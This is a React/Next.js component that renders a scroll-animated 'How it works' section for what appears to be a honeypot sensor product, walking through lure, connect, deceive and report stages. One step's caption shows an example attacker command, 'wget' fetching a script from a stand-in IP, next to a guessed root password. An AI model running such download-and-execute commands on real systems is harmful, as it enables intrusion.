"use client";

import dynamic from "next/dynamic";
import { useCallback, useRef, useState, useSyncExternalStore } from "react";
import { useReducedMotion } from "@/lib/use-media-query";
import { gsap, ScrollSmoother, type ScrollTrigger, useGSAP } from "@/lib/gsap";
import { cn } from "@/lib/utils";
import connect from "./assets/story-connect.webp";
import deceive from "./assets/story-deceive.webp";
import lure from "./assets/story-lure.webp";
import report from "./assets/story-report.webp";
import { Illustration } from "./Illustration";
import { Stage } from "./Stage";
import { storyState } from "./story/story-state";

const RoomCanvas = dynamic(() => import("./story/RoomCanvas"), { ssr: false });

const STEPS = [
  {
    title: "Lure",
    image: lure,
    body: "A sensor looks like an ordinary server with SSH and a web login. Nobody has a reason to connect to it, so every visit is worth your attention.",
    meta: "web-01  ·  ssh 22  ·  http 80",
  },
  {
    title: "Connect",
    image: connect,
    body: "Someone scanning the network finds the decoy and starts guessing passwords. They spend their time there instead of on a server that matters.",
    meta: "203.0.113.7  ·  root / 123456  ·  login failed",
  },
  {
    title: "Deceive",
    image: deceive,
    body: "A guess works, and they get a shell on a machine that does not exist. The files and commands look real. Nothing they type runs on your host.",
    meta: "root@web-01:~#  wget http://203.0.113.7/x.sh",
  },
  {
    title: "Report",
    image: report,
    body: "Logins, commands and downloads reach your dashboard within seconds, matched to MITRE ATT&CK techniques with the indicators ready to copy.",
    meta: "T1105 ingress tool transfer  ·  2 indicators  ·  alert sent",
  },
];

const subscribeNoop = () => () => {};

export function HowItWorks() {
  const section = useRef<HTMLElement>(null);
  const story = useRef<ScrollTrigger>(null);
  const [active, setActive] = useState(0);
  const reduce = useReducedMotion();
  // Static list on the server and under reduced motion; pinned story after hydration.
  const hydrated = useSyncExternalStore(subscribeNoop, () => true, () => false);
  const [failed, setFailed] = useState(false);
  const showStills = useCallback(() => setFailed(true), []);
  const pinned = hydrated && reduce === false && !failed;

  useGSAP(
    () => {
      if (!pinned) return;
      const root = section.current!;
      const steps = gsap.utils.toArray<HTMLElement>("[data-step]");
      const bars = gsap.utils.toArray<HTMLElement>("[data-bar]");
      const n = steps.length;

      gsap.set(steps.slice(1), { autoAlpha: 0, y: 24 });

      const tl = gsap.timeline({
        scrollTrigger: {
          trigger: root,
          start: "top top",
          end: "+=400%",
          pin: true,
          scrub: 0.6,
          anticipatePin: 1,
          onUpdate: (self) => {
            setActive(Math.min(n - 1, Math.floor(self.progress * n)));
          },
        },
      });

      story.current = tl.scrollTrigger!;
      // The room follows the scrubbed timeline, so it eases with the copy.
      tl.fromTo(
        storyState,
        { progress: 0 },
        { progress: 1, duration: 1, ease: "none", onUpdate: () => storyState.invalidate() },
        0,
      );

      // Each stage owns a quarter of the scroll; copy swaps at the boundary.
      for (let i = 1; i < n; i++) {
        const at = i / n;
        tl.to(steps[i - 1], { autoAlpha: 0, y: -24, duration: 0.04, ease: "power2.in" }, at - 0.02)
          .to(steps[i], { autoAlpha: 1, y: 0, duration: 0.05, ease: "power2.out" }, at);
      }
      bars.forEach((bar, i) => {
        tl.fromTo(bar, { scaleX: 0 }, { scaleX: 1, duration: 1 / n, ease: "none" }, i / n);
      });
      // Keep the timeline exactly 1 unit long so positions map to progress.
      tl.to({}, { duration: 0 }, 1);
    },
    { scope: section, dependencies: [pinned], revertOnUpdate: true },
  );

  const goTo = (i: number) => {
    const st = story.current;
    if (st) ScrollSmoother.get()?.scrollTo(st.start + ((i + 0.5) / STEPS.length) * (st.end - st.start), true);
  };

  return (
    <section
      ref={section}
      aria-labelledby="how-title"
      className={cn("relative", pinned && "isolate min-h-dvh overflow-hidden bg-bg")}
    >
      {pinned && (
        <>
          <Stage scene={RoomCanvas} onError={showStills} />
          <div
            aria-hidden="true"
            className="pointer-events-none absolute inset-0 -z-10 bg-gradient-to-t from-bg from-44% via-bg/80 via-58% to-bg/0 to-70% sm:from-30% sm:via-42% sm:to-55% lg:story-shade"
          />
        </>
      )}
      <div
        className={cn(
          "mx-auto grid max-w-[1200px] gap-10 px-6 lg:grid-cols-12",
          pinned ? "min-h-dvh content-end pb-10 lg:content-center lg:py-0" : "py-[clamp(4rem,8vw,7rem)]",
        )}
      >
        <div className={pinned ? "lg:col-span-5" : "lg:col-span-12"}>
          <h2
            id="how-title"
            className="text-display text-[clamp(1.75rem,3.2vw,2.5rem)] leading-[1.1] font-semibold tracking-[-0.015em] text-ink"
          >
            What happens when someone connects
          </h2>
          <p className="mt-4 max-w-[46ch] text-base text-ink-muted">
            The attacker sees a server. You see everything they do on it.
          </p>

          {pinned ? (
            <>
              <ol className="relative mt-10 grid">
                {STEPS.map((step, i) => (
                  <li
                    key={step.title}
                    data-step
                    className="col-start-1 row-start-1 grid grid-cols-[3rem_1fr] gap-4"
                  >
                    <span className="font-mono text-sm text-ink-muted">0{i + 1}</span>
                    <div>
                      <h3 className="text-lg font-medium text-ink">{step.title}</h3>
                      <p className="mt-2 max-w-[52ch] text-base text-ink-muted">{step.body}</p>
                      <p className="mt-4 font-mono text-xs text-ink-muted">{step.meta}</p>
                    </div>
                  </li>
                ))}
              </ol>
              <div className="mt-10 grid grid-cols-4 gap-2">
                {STEPS.map((step, i) => (
                  <button
                    key={step.title}
                    type="button"
                    onClick={() => goTo(i)}
                    aria-current={active === i ? "step" : undefined}
                    className="group flex flex-col gap-2 rounded-control py-2 text-left text-sm text-ink-muted transition-[color] duration-150 hover:text-ink aria-[current=step]:text-ink"
                  >
                    <span className="block h-0.5 w-full bg-border-strong transition-[background-color] duration-150 group-hover:bg-ink-subtle">
                      <span data-bar className="block h-full origin-left bg-accent" />
                    </span>
                    {step.title}
                  </button>
                ))}
              </div>
            </>
          ) : (
            <ol className="mt-12 grid gap-x-10 gap-y-14 md:grid-cols-2">
              {STEPS.map((step, i) => (
                <li key={step.title}>
                  <Illustration image={step.image} className="h-auto w-full rounded-panel border bg-surface/40" />
                  <div className="mt-6 grid grid-cols-[2rem_1fr] gap-3">
                    <span className="font-mono text-sm leading-[26px] text-ink-subtle">0{i + 1}</span>
                    <div>
                      <h3 className="text-lg font-medium text-ink">{step.title}</h3>
                      <p className="mt-2 max-w-[60ch] text-base text-ink-muted">{step.body}</p>
                      <p className="mt-4 font-mono text-xs text-ink-subtle">{step.meta}</p>
                    </div>
                  </div>
                </li>
              ))}
            </ol>
          )}
        </div>
      </div>
    </section>
  );
}
